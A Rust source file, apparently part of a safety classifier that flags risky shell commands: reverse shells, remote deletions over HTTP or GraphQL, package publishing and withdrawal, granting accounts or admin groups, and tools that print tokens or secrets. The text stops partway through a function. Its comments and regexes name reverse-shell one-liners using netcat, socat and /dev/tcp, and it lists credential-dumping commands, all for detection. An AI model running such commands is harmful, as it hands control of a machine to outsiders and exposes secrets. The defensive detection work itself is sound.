// What a command does beyond this computer's files: it hands a shell to
// someone elsewhere, prints a token, asks a web service to delete something,
// empties a table.
//
// All of it is read from the commands themselves (`shell`): who runs, with
// which options, against which host. A commit message or a search that only
// names one of these says nothing, `curl -X DELETE localhost:3000/…` is a test
// of one's own API and no loss, and a token that goes only to the service it
// is for stays home. Where a plain pattern can see the same thing it stands in
// risk.rs beside these, under the same label.

use std::sync::LazyLock;

use regex::Regex;

use super::shell::{self, base_name, Cmd, Pipeline, Simple};

/// A pattern in any case, with word boundaries in ASCII as risk.rs has them.
pub fn re(pattern: &str) -> Regex {
    Regex::new(&format!("(?i){}", super::ascii_boundaries(pattern))).expect("bad pattern")
}

// ── A shell for someone else ──────────────────────────────────────────────────

/// Whether the first word of `text` is a shell: `/bin/sh`, `bash -li`, `cmd.exe`.
fn names_shell(text: &str) -> bool {
    let first = text.trim_start().split([' ', ',']).next().unwrap_or("");
    let name = base_name(first.trim_matches(['"', '\'']));
    shell::SHELLS.contains(&name.as_str()) || matches!(name.as_str(), "cmd" | "powershell" | "pwsh")
}

/// bash's own network files, `/dev/tcp/host/port` and `/dev/udp/…`.
fn is_socket(path: &str) -> bool {
    let p = path.trim_matches(['"', '\'']).to_ascii_lowercase();
    p.starts_with("/dev/tcp/") || p.starts_with("/dev/udp/")
}

/// A shell that takes its commands from its input, or is told to be
/// interactive: `bash -i`, `sh`, `script -qc "bash -i"`.
fn listens(s: &Simple, c: &Cmd) -> bool {
    static INTERACTIVE: LazyLock<Regex> =
        LazyLock::new(|| re(r#"\b(ba|z|da|k|mk|a|fi)?sh(\.exe)?(\s+-\S+)*?\s+-\w*i\w*(\s|$|["'])"#));
    shell::SHELLS.contains(&c.name.as_str()) && shell::reads_program(c) || INTERACTIVE.is_match(&s.words.join(" "))
}

/// netcat or socat told to start a shell on the connection: `nc -e /bin/sh`,
/// `ncat --exec bash`, `socat TCP:h:1 EXEC:'bash -li',pty`. OpenBSD's `nc -c`
/// is TLS and takes no program; what follows it is a host, not a shell.
fn serves_shell(c: &Cmd) -> bool {
    if c.name == "socat" {
        let shell = |a: &String| {
            let lower = a.to_ascii_lowercase();
            ["exec:", "system:", "shell:"].iter().any(|k| lower.strip_prefix(k).is_some_and(names_shell))
        };
        return c.args.iter().any(shell) && c.args.iter().any(|a| shell::socat_network(a));
    }
    if !shell::carries(c) || c.name == "telnet" || c.name == "openssl" {
        return false;
    }
    let mut args = c.args.iter();
    while let Some(a) = args.next() {
        let value = if let Some(long) = a.strip_prefix("--") {
            let (key, inline) = long.split_once('=').map_or((long, None), |(k, v)| (k, Some(v)));
            if !matches!(key, "exec" | "sh-exec") {
                continue;
            }
            inline.or_else(|| args.next().map(String::as_str))
        } else {
            // `-e /bin/sh`, `-nve /bin/sh`, `-e/bin/sh`: the letter takes the
            // rest of its group, or the next word.
            let Some(group) = a.strip_prefix('-') else { continue };
            let Some(at) = group.find(['e', 'c']) else { continue };
            Some(&group[at + 1..]).filter(|rest| !rest.is_empty()).or_else(|| args.next().map(String::as_str))
        };
        if value.is_some_and(names_shell) {
            return true;
        }
    }
    false
}

/// Code that opens a connection of its own.
static SOCKET_IN_CODE: LazyLock<Regex> = LazyLock::new(|| {
    re(
        r#"\bsocket\.(socket|create_connection|af_inet|tcp)\b|\bfrom\s+socket\s+import\b|\bfsockopen\b|\bstream_socket_client\b|\bsocket_create\b|\btcpsocket\b|\brequire\s*\(\s*["'](node:)?net["']\s*\)|\bfrom\s+["'](node:)?net["']|\bio::socket\b|\bsockaddr_in\b|/inet/(tcp|udp)/"#,
    )
});

/// Code that ties a shell to a connection: its descriptors copied over the
/// program's own, a terminal spawned on them, a child whose input is the socket.
static SHELL_ON_SOCKET: LazyLock<Regex> = LazyLock::new(|| {
    re(
        r#"\bdup2\s*\(|\bpty\.spawn\s*\(|\bopen\s*\(?\s*std(in|out|err)\s*,\s*["']?\s*[<>+]*&|\bstd(in|out)->fdopen\b|\b(ba|z|da|k|a)?sh\s+-\w*i\w*\s*\d*[<>]&|\.pipe\s*\(\s*\w+(\.\w+)*\.stdin\b|\bproc_open\s*\(\s*["']?(/\w+)*/?(ba|z|da)?sh\b|\bstdin\s*=\s*(\w*sock\w*|s|c|conn|client)\b"#,
    )
});

/// Code that takes text from a connection and runs text: which text it runs
/// is not told, so this is worth a hold, not an alarm.
static RUNS_RECEIVED: LazyLock<(Regex, Regex)> = LazyLock::new(|| {
    (
        re(r"\.recv(_into)?\s*\(|\bfgets\s*\(|\bfread\s*\(|\.gets\b|\|&\s*getline\b"),
        re(
            r"\b(popen|system|check_output|getoutput|shell_exec|passthru|execsync|spawnsync|exec|eval)\b|\|\s*getline\b|\|&\s*getline\b",
        ),
    )
});

/// Code that hands a shell to whoever is at the other end of a connection: the
/// part of it that ties the two together.
pub fn code_opens_shell(code: &str) -> Option<&str> {
    SHELL_ON_SOCKET.find(code).filter(|_| SOCKET_IN_CODE.is_match(code)).map(|m| m.as_str())
}

/// The program an interpreter is handed in the command itself.
pub fn program(s: &Simple, c: &Cmd) -> Option<String> {
    match c.name.as_str() {
        "awk" | "gawk" | "mawk" | "nawk" => shell::awk_program(c.args).map(str::to_string),
        "lua" | "luajit" => c.args.iter().position(|a| a == "-e").and_then(|i| c.args.get(i + 1)).cloned(),
        _ => shell::code_of(s, c),
    }
}

/// A shell in the middle of a pipe whose end feeds its beginning: `cat f | sh
/// -i 2>&1 | nc h 1 > f`, with a named pipe for `f`. A script piped to `nc`
/// alone (`make 2>&1 | nc termbin.com 9999`) only sends its output.
fn looped(pipe: &Pipeline) -> Option<String> {
    let commands: Vec<Option<Cmd>> = pipe.stages.iter().map(|s| shell::command(&s.words)).collect();
    let end = commands.iter().rposition(|c| c.as_ref().is_some_and(shell::carries))?;
    let start =
        pipe.stages[..end].iter().zip(&commands).position(|(s, c)| c.as_ref().is_some_and(|c| listens(s, c)))?;
    let kept: Vec<&str> = pipe.stages[end..]
        .iter()
        .flat_map(|s| &s.redirects)
        .filter(|r| r.op.starts_with('>') || r.op == "&>" || r.op == "<>")
        .map(|r| r.target.as_str())
        .take(16)
        .collect();
    let fed = pipe.stages[..=start].iter().any(|s| {
        s.words.iter().any(|w| kept.contains(&w.as_str()))
            || s.redirects.iter().any(|r| r.op.starts_with('<') && kept.contains(&r.target.as_str()))
    });
    fed.then(|| pipe.stages.iter().map(Simple::text).collect::<Vec<_>>().join(" | "))
}

/// A shell on this computer that someone elsewhere types into: its input and
/// output are a network connection, whichever program ties them together.
pub fn opens_reverse_shell(pipes: &[Pipeline]) -> Option<String> {
    let mut hit = None;
    shell::each(pipes, |s, c| {
        if hit.is_some() {
            return;
        }
        let code = program(s, c);
        if let Some(part) = code.as_deref().and_then(code_opens_shell) {
            hit = Some(part.to_string());
        } else if s.redirects.iter().any(|r| is_socket(&r.target)) && listens(s, c) || serves_shell(c) {
            hit = Some(s.text());
        }
    });
    hit.or_else(|| pipes.iter().find_map(looped))
}

/// An inline program that both listens to a connection and runs text.
pub fn runs_received_text(pipes: &[Pipeline]) -> Option<String> {
    shell::first(pipes, |s, c| {
        program(s, c).is_some_and(|code| {
            SOCKET_IN_CODE.is_match(&code) && RUNS_RECEIVED.0.is_match(&code) && RUNS_RECEIVED.1.is_match(&code)
        })
    })
}

// ── Web requests ──────────────────────────────────────────────────────────────

/// The host an address names, in lower case; None when it is not spelled out
/// (`$API/items`). `:3000/x` is HTTPie's for this computer.
pub fn host_of(address: &str) -> Option<String> {
    let a = address.trim_matches(['"', '\'']);
    let rest = a.split_once("://").map_or(a, |(_, rest)| rest);
    if rest.starts_with(['$', '%', '{', '`']) {
        return None;
    }
    let authority = rest.split(['/', '?', '#']).next().unwrap_or("");
    let host = authority.rsplit('@').next().unwrap_or("");
    let host = match host.strip_prefix('[') {
        Some(v6) => v6.split(']').next().unwrap_or(""),
        None => host.split(':').next().unwrap_or(""),
    };
    Some(host.to_ascii_lowercase())
}

/// This computer, the names kept for testing on it (`.localhost`, `.test`,
/// `.local`) and a bare name, which only the project's own containers have
/// (`http://api:3000`).
pub fn is_local(host: &str) -> bool {
    host.starts_with("127.")
        || matches!(host, "0.0.0.0" | "::1" | "host.docker.internal")
        || [".localhost", ".test", ".local"].iter().any(|end| host.ends_with(end))
        || !host.contains(['.', ':', '$'])
}

/// A request a command line client makes.
#[derive(Default)]
pub struct Request {
    method: String,
    pub addresses: Vec<String>,
    /// It has a body, so it is a POST when no method is named.
    sends: bool,
    /// It goes another way than its address says: through a proxy, a socket, or as a file
    /// of settings tells it.
    detour: bool,
}

impl Request {
    /// Goes to another machine, or to one the command does not name.
    fn leaves(&self) -> bool {
        self.detour
            || self.addresses.is_empty()
            || self.addresses.iter().any(|a| host_of(a).is_none_or(|h| !is_local(&h)))
    }

    /// Every address is a program's on this computer, and that is where it goes. Not where the
    /// program does all it is told to this computer itself: Docker, by its own ports.
    pub fn stays(&self, here: impl Fn(&str) -> bool) -> bool {
        static DOCKER: LazyLock<Regex> = LazyLock::new(|| re(r"^(\w+://)?[^/?#]*:237[56]([/?#]|$)"));
        let own = |a: &String| host_of(a).is_some_and(|h| here(&h)) && !DOCKER.is_match(a);
        !self.detour && !self.addresses.is_empty() && self.addresses.iter().all(own)
    }
}

/// Options that send a request another way, each also with something after it
/// (`--socks5-hostname`), and shortened (`--prox`).
const DETOURS: &[&str] = &[
    "proxy",
    "preproxy",
    "socks4",
    "socks5",
    "connect-to",
    "resolve",
    "unix-socket",
    "abstract-unix-socket",
    "config",
];

fn is_detour(option: &str) -> bool {
    DETOURS.iter().any(|known| option.starts_with(known) || option.len() > 3 && known.starts_with(option))
}

/// What looks like an address: a scheme, a variable that may hold one, or a
/// host with a path, a port or a dot.
fn looks_like_address(word: &str) -> bool {
    static HOST: LazyLock<Regex> =
        LazyLock::new(|| re(r"^(\[[0-9a-f:]+\]|[\w.-]+)?(:\d+)(/|\?|$)|^[\w-]+(\.[\w-]+)+(/|\?|$)|^localhost(/|$)"));
    word.contains("://") || word.starts_with('$') || HOST.is_match(word)
}

fn curl_request(args: &[String]) -> Request {
    let mut q = Request::default();
    let mut spelled = Vec::new();
    let mut bare = Vec::new();
    let mut i = 0;
    while let Some(a) = args.get(i) {
        i += 1;
        if let Some(long) = a.strip_prefix("--") {
            let (key, inline) = long.split_once('=').map_or((long, None), |(k, v)| (k, Some(v.to_string())));
            let mut value = || {
                inline.clone().or_else(|| {
                    i += 1;
                    args.get(i - 1).cloned()
                })
            };
            q.detour |= is_detour(key);
            match key {
                "request" => q.method = value().unwrap_or_default(),
                "url" => spelled.extend(value()),
                "json" | "upload-file" => {
                    q.sends = true;
                    value();
                }
                k if k == "data" || k.starts_with("data-") || k.starts_with("form") => {
                    q.sends = true;
                    value();
                }
                "header" | "user" | "output" | "max-time" | "connect-timeout" | "retry" | "user-agent"
                | "write-out" | "cookie" | "cookie-jar" | "referer" | "proxy" | "cacert" | "cert" | "key"
                | "resolve" | "oauth2-bearer" | "config" => {
                    value();
                }
                _ => {}
            }
        } else if a.len() > 1 && a.starts_with('-') {
            // `-sX DELETE`, `-XDELETE`: the first letter that takes a value
            // takes the rest of its group, or the next word.
            if let Some((at, letter)) = a.char_indices().skip(1).find(|(_, l)| shell::CURL_VALUE.contains(*l)) {
                let rest = &a[at + letter.len_utf8()..];
                let value = if rest.is_empty() {
                    i += 1;
                    args.get(i - 1).cloned()
                } else {
                    Some(rest.to_string())
                };
                match letter {
                    'X' => q.method = value.unwrap_or_default(),
                    'd' | 'F' | 'T' => q.sends = true,
                    'x' | 'K' => q.detour = true,
                    _ => {}
                }
            }
        } else if a.contains("://") {
            spelled.push(a.clone());
        } else if looks_like_address(a) {
            bare.push(a.clone());
        }
    }
    // A word after an option this reading does not know may be its value; an
    // address with a scheme leaves no doubt.
    q.addresses = if spelled.is_empty() { bare } else { spelled };
    q
}

/// The request `c` makes, when it is a web client this module knows: curl,
/// wget, HTTPie and xh, PowerShell's Invoke-WebRequest and Invoke-RestMethod.
pub fn request(c: &Cmd) -> Option<Request> {
    let args = c.args;
    let mut q = match c.name.as_str() {
        "curl" => curl_request(args),
        "wget" | "wget2" => {
            let long = |name: &str| {
                args.iter().enumerate().find_map(|(i, a)| match a.strip_prefix(name)? {
                    "" => args.get(i + 1).cloned(),
                    rest => rest.strip_prefix('=').map(str::to_string),
                })
            };
            // `-e http_proxy=…`, `-i addresses.txt`, also at the end of a group: `-qe`.
            let told = |a: &String| {
                let first = |group: &str| group.chars().find(|l| "eoaiBtOTwQPUlARDIX".contains(*l));
                match a.strip_prefix("--") {
                    Some(long) => is_detour(long) || ["execute", "input-file"].iter().any(|k| long.starts_with(k)),
                    None => a.strip_prefix('-').and_then(first).is_some_and(|l| matches!(l, 'e' | 'i')),
                }
            };
            Request {
                method: long("--method").unwrap_or_default(),
                sends: args.iter().any(|a| a.starts_with("--post-") || a.starts_with("--body-")),
                addresses: args.iter().filter(|a| !a.starts_with('-') && looks_like_address(a)).cloned().collect(),
                detour: args.iter().any(told),
            }
        }
        "http" | "https" | "xh" | "xhs" => {
            let plain: Vec<&String> = args.iter().filter(|a| !a.starts_with('-')).collect();
            let named = plain.first().filter(|m| !m.is_empty() && m.chars().all(|l| l.is_ascii_alphabetic()));
            let at = usize::from(named.is_some() && plain.len() > 1);
            Request {
                method: named.filter(|_| at == 1).map(|m| m.to_string()).unwrap_or_default(),
                addresses: plain.get(at).map(|a| a.to_string()).into_iter().collect(),
                sends: plain.len() > at + 1,
                detour: args.iter().any(|a| a.starts_with("--proxy")),
            }
        }
        "iwr" | "irm" | "invoke-webrequest" | "invoke-restmethod" => {
            // `-Method Delete`, `-Method:Delete`, any start of it.
            let named = |full: &str, min: usize| {
                shell::ps_value(args, full, min).map(str::to_string).or_else(|| {
                    args.iter().find_map(|a| {
                        let (key, value) = a.split_once(':')?;
                        let key = key.strip_prefix('-')?.to_ascii_lowercase();
                        (key.len() >= min && full.starts_with(&key)).then(|| value.to_string())
                    })
                })
            };
            Request {
                method: named("method", 1).or_else(|| named("custommethod", 2)).unwrap_or_default(),
                addresses: named("uri", 1)
                    .map(|a| vec![a])
                    .unwrap_or_else(|| args.iter().filter(|a| looks_like_address(a)).cloned().collect()),
                sends: named("body", 1).is_some(),
                detour: named("proxy", 2).is_some(),
            }
        }
        _ => return None,
    };
    q.method = q.method.trim_matches(['"', '\'']).to_ascii_uppercase();
    Some(q)
}

/// Verbs that say something is gone afterwards. Not "remove": a label or a
/// member is removed from a thing, and the thing stays.
const DELETES: &[&str] = &["delete", "destroy", "purge", "wipe", "drop", "terminate", "erase"];

fn says_delete(name: &str) -> bool {
    super::name_words(name).iter().any(|w| DELETES.contains(&w.as_str()))
}

/// The field of a GraphQL mutation that deletes: `volumeDelete` in `mutation {
/// volumeDelete(…) }`. GraphQL sends everything as a POST, so the method says
/// nothing.
fn deleting_mutation(text: &str) -> Option<&str> {
    static MUTATION: LazyLock<Regex> = LazyLock::new(|| re(r"\bmutation\b[^{]*\{"));
    static FIELD: LazyLock<Regex> = LazyLock::new(|| re(r"\b([a-z_]\w*)\s*[({]"));
    let body = &text[MUTATION.find(text)?.end()..];
    FIELD.captures_iter(body).take(64).filter_map(|c| c.get(1)).map(|m| m.as_str()).find(|name| says_delete(name))
}

/// What a request hands over in the command line itself, one text at a time.
fn bodies(s: &Simple, args: &[String]) -> Vec<String> {
    let mut v = args.to_vec();
    v.push(s.heredoc.clone());
    v.extend(s.redirects.iter().filter(|r| r.op == "<<<").map(|r| r.target.clone()));
    v
}

/// Code that asks a web service elsewhere to delete something: requests, httpx
/// and axios, `fetch(…, { method: "DELETE" })`, a mutation that deletes. The
/// address has to stand in it, on another machine: `requests.delete(url)` in a
/// test says too little.
pub fn code_deletes(code: &str) -> Option<&str> {
    static SENDS: LazyLock<Regex> =
        LazyLock::new(|| re(r#"\b(requests|httpx|axios)\.delete\s*\(|\bmethod["']?\s*[:=]\s*["']delete["']"#));
    static ADDRESS: LazyLock<Regex> = LazyLock::new(|| re(r#"https?://[^\s"'`)\\]+"#));
    SENDS
        .find(code)
        .map(|m| m.as_str())
        .or_else(|| deleting_mutation(code))
        .filter(|_| ADDRESS.find_iter(code).take(64).any(|a| host_of(a.as_str()).is_some_and(|h| !is_local(&h))))
}

/// A web service elsewhere is asked to delete something: `curl -X DELETE`, a
/// GraphQL mutation that deletes, a POST to `…/delete`. In April 2026 one
/// `volumeDelete` took a company's production database and its backups with it.
/// Answers with the word or the address that says so.
pub fn deletes_over_http(pipes: &[Pipeline]) -> Option<String> {
    let mut hit = None;
    shell::each(pipes, |s, c| {
        if hit.is_some() {
            return;
        }
        if let Some(part) = program(s, c).as_deref().and_then(code_deletes) {
            hit = Some(part.to_string());
            return;
        }
        let Some(q) = request(c).filter(Request::leaves) else { return };
        let last_step = |a: &&String| {
            let path = a.split(['?', '#']).next().unwrap_or("");
            let path = path.split_once("://").map_or(path, |(_, rest)| rest);
            path.contains('/') && path.rsplit('/').next().is_some_and(says_delete)
        };
        let posts = q.sends || matches!(q.method.as_str(), "POST" | "PUT" | "PATCH");
        hit = if q.method == "DELETE" {
            Some("DELETE".to_string())
        } else if let Some(field) = bodies(s, c.args).iter().find_map(|b| deleting_mutation(b)) {
            Some(field.to_string())
        } else {
            q.addresses.iter().find(last_step).filter(|_| posts).cloned()
        };
    });
    // The body may come through the pipe: `echo '{"query":"mutation …"}' | curl -d @- …`.
    hit.or_else(|| {
        pipes.iter().filter(|p| p.stages.len() > 1).find_map(|p| {
            let sent = p.stages.iter().rposition(|s| {
                let leaves = |c: Cmd| request(&c).is_some_and(|q| q.leaves());
                s.words.iter().any(|w| w.ends_with("@-")) && shell::command(&s.words).is_some_and(leaves)
            })?;
            let said = p.stages[..sent].iter().flat_map(shell::emitted);
            said.into_iter().find_map(|t| deleting_mutation(&t).map(str::to_string))
        })
    })
}

/// `gh api graphql -f query='mutation { deleteRef(…) }'`.
pub fn deletes_over_github_graphql(pipes: &[Pipeline]) -> Option<String> {
    let mut hit = None;
    shell::each(pipes, |s, c| {
        if hit.is_none() && c.name == "gh" && shell::says(c.args, &["api", "graphql"]) {
            hit = bodies(s, c.args).iter().find_map(|b| deleting_mutation(b).map(str::to_string));
        }
    });
    hit
}

// ── What was published, and who may come in ───────────────────────────────────

/// A release tool that publishes what it finds, where it runs and not where it is only named:
/// `npx semantic-release`, `mvn clean deploy`, `./gradlew :lib:publish`.
pub fn publishes_release(pipes: &[Pipeline]) -> Option<String> {
    let last = |task: &str| task.rsplit(':').next().unwrap_or_default().to_ascii_lowercase();
    // Not `publishToMavenLocal`: that is this computer.
    let abroad = ["publishallpublicationsto", "publishtomavencentral", "publishtosonatype"];
    shell::first(pipes, |_, c| {
        let publishes = match shell::tool(c).trim_end_matches(".cmd") {
            "semantic-release" | "release-it" => true,
            "mvn" | "mvnw" | "mvnd" => c.args.iter().any(|a| matches!(last(a).as_str(), "deploy" | "deploy-file")),
            "gradle" | "gradlew" => {
                c.args.iter().map(|a| last(a)).any(|a| a == "publish" || abroad.iter().any(|to| a.starts_with(to)))
            }
            _ => false,
        };
        publishes
            && !c.args.iter().any(|a| matches!(a.as_str(), "--dry-run" | "--help" | "-h" | "-d" | "-m" | "--version"))
    })
}

/// `--help`, `--dry-run`: the command says what it would do and does nothing.
/// Not when the word may be what the option before it takes (`-m --dry-run`),
/// nor with a `false` after it; and `-h` names a host as often as it asks for
/// help, but only help comes last. A dry run counts for the programs that have
/// one (`tool`): another may not mind the word and go ahead.
pub fn only_says(tool: &str, args: &[String]) -> bool {
    const DRY: &[&str] = &["helm", "aws", "rclone", "gcloud", "pulumi", "npm", "pnpm"];
    const FLAGS: &[&str] = &[
        "-y",
        "--yes",
        "--force",
        "--wait",
        "--all",
        "--delete",
        "--recursive",
        "--verbose",
        "-P",
        "--progress",
        "--auto-approve",
        "-auto-approve",
    ];
    let args: Vec<&str> = args.iter().map(String::as_str).take_while(|a| *a != "--").collect();
    args.iter().enumerate().any(|(i, a)| {
        let next = args.get(i + 1);
        let asks = match *a {
            "--help" => true,
            "-h" => next.is_none(),
            "--dry-run" => DRY.contains(&tool) && !matches!(next, Some(&("false" | "0" | "no"))),
            "--dry-run=client" | "--dry-run=server" if matches!(tool, "kubectl" | "oc") => true,
            "--dryrun" | "--preview-only" | "--dry-run=true" | "--dry-run=client" | "--dry-run=server" => {
                DRY.contains(&tool)
            }
            _ => false,
        };
        let before = i.checked_sub(1).map_or("", |i| args[i]);
        asks && (!before.starts_with('-') || before.contains('=') || FLAGS.contains(&before))
    })
}

/// Whether the first word of `args` that is no option, and no option's value,
/// is `verb`: `npm --workspace app unpublish` says it, `npm install deprecate`
/// installs a package of that name.
fn verb_is(args: &[String], verb: &str) -> bool {
    // These take nothing: the word after them is not their value.
    const FLAGS: &[&str] = &["-g", "--global", "-D", "--save-dev", "-y", "--yes", "-f", "--force", "-s", "--silent"];
    let mut after_option = false;
    for a in args {
        if a.starts_with('-') || a.starts_with('+') {
            after_option = a.starts_with('-') && !a.contains('=') && !FLAGS.contains(&a.as_str());
        } else if a == verb {
            return true;
        } else if !after_option {
            return false;
        } else {
            after_option = false;
        }
    }
    false
}

/// Takes back what others may already use: `npm unpublish`, `cargo yank`, `gh
/// release delete`.
pub fn withdraws_release(pipes: &[Pipeline]) -> Option<String> {
    shell::first(pipes, |_, c| {
        let says = |words: &[&str]| shell::says(c.args, words);
        let tool = c.name.as_str();
        match tool {
            "npm" | "pnpm" | "yarn" | "bun" if verb_is(c.args, "unpublish") => !only_says(tool, c.args),
            _ if only_says("", c.args) => false,
            // An empty message takes the warning off again.
            "npm" | "pnpm" | "yarn" => verb_is(c.args, "deprecate") && !c.args.last().is_some_and(String::is_empty),
            "cargo" => verb_is(c.args, "yank") && !c.args.iter().any(|a| a == "--undo"),
            "gem" => verb_is(c.args, "yank"),
            "vsce" => verb_is(c.args, "unpublish"),
            "gh" | "glab" => says(&["release", "delete"]) || says(&["release", "delete-asset"]),
            "dotnet" => says(&["nuget", "delete"]),
            _ => false,
        }
    })
}

/// The groups `usermod` puts a user in: `-aG sudo,docker`, `-aGsudo`,
/// `--groups=wheel`.
fn new_groups(args: &[String]) -> impl Iterator<Item = &str> {
    args.iter().enumerate().flat_map(|(i, a)| {
        let next = args.get(i + 1).map_or("", String::as_str);
        let groups = match a.strip_prefix("--") {
            Some("groups") => next,
            Some(long) => long.strip_prefix("groups=").unwrap_or(""),
            None if a.starts_with('-') => match a.split_once('G') {
                Some((_, "")) => next,
                Some((_, attached)) => attached,
                None => "",
            },
            None => "",
        };
        groups.split(',')
    })
}

/// Gives someone a way in that stays: an account on this computer or an
/// administrator's rights, a key on GitHub, a say over a published package.
pub fn gives_access(pipes: &[Pipeline]) -> Option<String> {
    const ADMINS: &[&str] = &["sudo", "wheel", "admin", "adm", "root", "docker", "lxd"];
    shell::first(pipes, |_, c| {
        let has = |names: &[&str]| c.args.iter().any(|a| names.iter().any(|n| a.eq_ignore_ascii_case(n)));
        let holds = |part: &str| c.args.iter().any(|a| a.to_ascii_lowercase().contains(part));
        let says = |words: &[&str]| shell::says(c.args, words);
        let plain: Vec<&str> = c.args.iter().map(String::as_str).filter(|a| !a.starts_with('-')).collect();
        match c.name.as_str() {
            "net" | "net1" => {
                has(&["/add", "/active:yes"]) && (says(&["user"]) || says(&["localgroup"]) || says(&["group"]))
            }
            "new-localuser" | "enable-localuser" | "add-localgroupmember" | "new-aduser" | "add-adgroupmember" => true,
            "sysadminctl" => has(&["-adduser"]),
            "dscl" => {
                (holds("/users/") || holds("/groups/admin"))
                    && has(&["-create", "create", "-append", "append", "-merge", "merge", "-passwd", "passwd"])
            }
            "dseditgroup" => has(&["-a"]),
            _ if only_says("", c.args) => false,
            // `useradd -D` prints the defaults.
            "useradd" | "adduser" | "newusers" => !plain.is_empty(),
            "usermod" => new_groups(c.args).any(|g| ADMINS.contains(&g)),
            // `gpasswd -a mallory docker`, `addgroup mallory docker`.
            "gpasswd" | "addgroup" => {
                plain.len() > 1
                    && plain.last().is_some_and(|g| ADMINS.contains(g))
                    && (c.name == "addgroup" || has(&["-a", "--add", "-m", "--members"]))
            }
            "gh" => {
                says(&["ssh-key", "add"])
                    || says(&["gpg-key", "add"])
                    || says(&["deploy-key", "add"])
                    || says(&["api"]) && holds("/collaborators/") && has(&["put", "-xput", "--method=put"])
            }
            "npm" => says(&["owner", "add"]) || says(&["access", "grant"]),
            "cargo" | "gem" => verb_is(c.args, "owner") && has(&["-a", "--add"]),
            _ => false,
        }
    })
}

// ── Tokens and passwords a tool prints ────────────────────────────────────────

/// Command line tools that print what they keep safe: the programs, the words
/// that ask for it, and options of which one has to be there (none: any way).
const PRINTERS: &[(&[&str], &[&str], &[&str])] = &[
    (&["gh"], &["auth", "token"], &[]),
    (&["gh", "glab"], &["auth", "status"], &["-t", "--show-token"]),
    (&["gcloud"], &["auth", "print-access-token"], &[]),
    (&["gcloud"], &["auth", "print-identity-token"], &[]),
    (&["gcloud"], &["application-default", "print-access-token"], &[]),
    (&["gcloud"], &["versions", "access"], &[]),
    (&["aws"], &["configure", "export-credentials"], &[]),
    (&["aws"], &["secretsmanager", "get-secret-value"], &[]),
    (&["aws"], &["secretsmanager", "batch-get-secret-value"], &[]),
    (&["aws"], &["sts", "get-session-token"], &[]),
    (&["aws"], &["sts", "assume-role"], &[]),
    (&["aws"], &["iam", "create-access-key"], &[]),
    (&["aws"], &["ssm", "get-parameter"], &["--with-decryption"]),
    (&["aws"], &["ssm", "get-parameters"], &["--with-decryption"]),
    (&["aws"], &["ssm", "get-parameters-by-path"], &["--with-decryption"]),
    (&["az"], &["account", "get-access-token"], &[]),
    (&["az"], &["secret", "show"], &[]),
    (&["az"], &["keys", "list"], &[]),
    (&["az"], &["credential", "show"], &[]),
    (&["kubectl", "oc"], &["create", "token"], &[]),
    (&["kubectl", "oc"], &["config", "view"], &["--raw"]),
    (&["oc"], &["whoami"], &["-t", "--show-token"]),
    (&["vault"], &["read"], &[]),
    (&["vault"], &["kv", "get"], &[]),
    (&["vault"], &["print", "token"], &[]),
    (&["vault"], &["token", "create"], &[]),
    (&["op"], &["read"], &[]),
    (&["op"], &["item", "get"], &[]),
    (&["bw"], &["get", "password"], &[]),
    (&["bw"], &["get", "item"], &[]),
    (&["bw"], &["export"], &[]),
    (&["bws"], &["secret", "get"], &[]),
    (&["bws"], &["secret", "list"], &[]),
    (&["rbw"], &["get"], &[]),
    (&["pass", "gopass", "lpass", "keepassxc-cli"], &["show"], &[]),
    (&["secret-tool"], &["lookup"], &[]),
    (&["secret-tool"], &["search"], &[]),
    (&["doppler"], &["secrets", "get"], &[]),
    (&["doppler"], &["secrets", "download"], &[]),
    (&["infisical"], &["export"], &[]),
    (&["chamber"], &["read"], &[]),
    (&["chamber"], &["export"], &[]),
    (&["sops"], &["decrypt"], &[]),
    (&["sops"], &[], &["-d", "--decrypt"]),
    (&["ansible-vault"], &["view"], &[]),
    (&["ansible-vault"], &["decrypt"], &[]),
    (&["gpg", "gpg2"], &[], &["--export-secret-keys", "--export-secret-subkeys"]),
    (&["heroku"], &["config"], &[]),
    (&["heroku"], &["config:get"], &[]),
    (&["heroku"], &["auth:token"], &[]),
    (&["heroku"], &["pg:credentials:url"], &[]),
    (&["fly", "flyctl"], &["auth", "token"], &[]),
    (&["fly", "flyctl"], &["tokens", "create"], &[]),
    (&["netlify"], &["env:get"], &[]),
    (&["firebase"], &["functions:secrets:access"], &[]),
    (&["firebase"], &["login:ci"], &[]),
    (&["supabase"], &["projects", "api-keys"], &[]),
    (&["npm"], &["token", "create"], &[]),
    (&["git"], &["credential", "fill"], &[]),
    (&["claude"], &["setup-token"], &[]),
];

/// `rbw get -f username x`, `vault kv get -field=username x`: a password
/// manager asked for the name beside the password, and for nothing else.
fn asks_who(c: &Cmd) -> bool {
    let options: &[&str] = match c.name.as_str() {
        "rbw" => &["-f", "--field"],
        "op" => &["--fields"],
        "vault" => &["-field", "--field"],
        _ => return false,
    };
    let is_name = |f: &str| {
        let f = f.trim_start_matches("label=").to_ascii_lowercase();
        matches!(f.as_str(), "username" | "user" | "login" | "email" | "url" | "uri" | "website")
    };
    let mut fields = c.args.iter().enumerate().filter_map(|(i, a)| match a.split_once('=') {
        Some((option, value)) => options.contains(&option).then_some(value),
        None => options.contains(&a.as_str()).then(|| c.args.get(i + 1).map_or("", String::as_str)),
    });
    let Some(first) = fields.next() else { return false };
    std::iter::once(first).chain(fields).all(|f| f.split(',').all(is_name))
}

fn is_printer(c: &Cmd) -> bool {
    let has = |names: &[&str]| c.args.iter().any(|a| names.contains(&a.as_str()));
    if only_says("", c.args) || asks_who(c) {
        return false;
    }
    let known = PRINTERS.iter().any(|(tools, words, with)| {
        tools.contains(&c.name.as_str()) && shell::says(c.args, words) && (with.is_empty() || has(with))
    });
    let plain: Vec<&str> = c.args.iter().map(String::as_str).filter(|a| !a.starts_with('-')).collect();
    known
        || match c.name.as_str() {
            // `kubectl get secret x -o yaml` prints it; without `-o` it lists names.
            "kubectl" | "oc" => {
                let secret = |w: &str| w.split(',').any(|k| matches!(k.split('/').next(), Some("secret" | "secrets")));
                // `-o name`, or a path that only asks for names.
                let shown = |v: &str| {
                    !matches!(v.trim_start_matches('='), "" | "name" | "wide")
                        && (!v.contains("metadata") || v.contains(".data"))
                };
                plain.iter().skip_while(|w| **w != "get").nth(1).is_some_and(|w| secret(w))
                    && c.args.iter().enumerate().any(|(i, a)| {
                        match a.strip_prefix("--output").or(a.strip_prefix("-o")) {
                            Some("") => c.args.get(i + 1).is_some_and(|v| shown(v)),
                            Some(v) => shown(v),
                            None => false,
                        }
                    })
            }
            // Alone they print every value; `doppler secrets set` does not.
            "doppler" | "infisical" => plain == ["secrets"] && !has(&["--only-names"]),
